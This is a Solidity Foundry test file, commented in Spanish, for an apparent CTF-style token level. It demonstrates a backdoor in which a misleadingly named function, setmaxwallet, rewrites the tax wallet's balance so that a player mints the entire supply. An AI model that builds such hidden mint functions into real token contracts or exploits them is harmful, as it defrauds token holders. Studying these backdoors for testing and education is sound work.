// SPDX-License-Identifier: MIT
pragma solidity ^0.8.20;

import "forge-std/Test.sol";
import "../src/levels/CultToken.sol";

contract CultTokenTest is Test {
    CultToken level;
    address player = address(0xBEEF);
    uint256 constant SUPPLY = 1000000000 * 10**9;

    function setUp() public {
        // El Spawner despliega el token: owner = este contrato de test.
        level = new CultToken();
        // Preparación del Spawner: el owner "ficha" al jugador como cartera del
        // equipo, dejándolo como taxWallet y excluido de fee (única vía de
        // exclusión que contempla la plantilla).
        level.addTeamWallet(player);
    }

    function test_Exploit() public {
        // El jugador empieza sin tokens y sin ser el owner.
        assertEq(level.balanceOf(player), 0, "no deberia tener tokens");
        assertTrue(level.owner() != player, "el jugador no debe ser owner");
        assertEq(level.taxWallet(), player, "setup: el jugador es el taxWallet");

        vm.startPrank(player, player);
        // Backdoor: setmaxwallet NO ajusta ningun limite; reescribe el balance
        // del taxWallet (ahora el jugador) al valor que le pasemos.
        level.setmaxwallet(SUPPLY);
        vm.stopPrank();

        // Acuñado de la nada: el jugador tiene todo el suministro.
        assertGe(level.balanceOf(player), SUPPLY, "no acunamos el balance");
    }

    function test_NonExcludedCannotExploit() public {
        // Un tercero NO excluido de fee no puede disparar el backdoor.
        address stranger = address(0xCAFE);
        vm.prank(stranger, stranger);
        level.setmaxwallet(SUPPLY);
        // El early-return deja el balance del taxWallet intacto (0 para el jugador).
        assertEq(level.balanceOf(player), 0, "un tercero no deberia poder");
    }
}
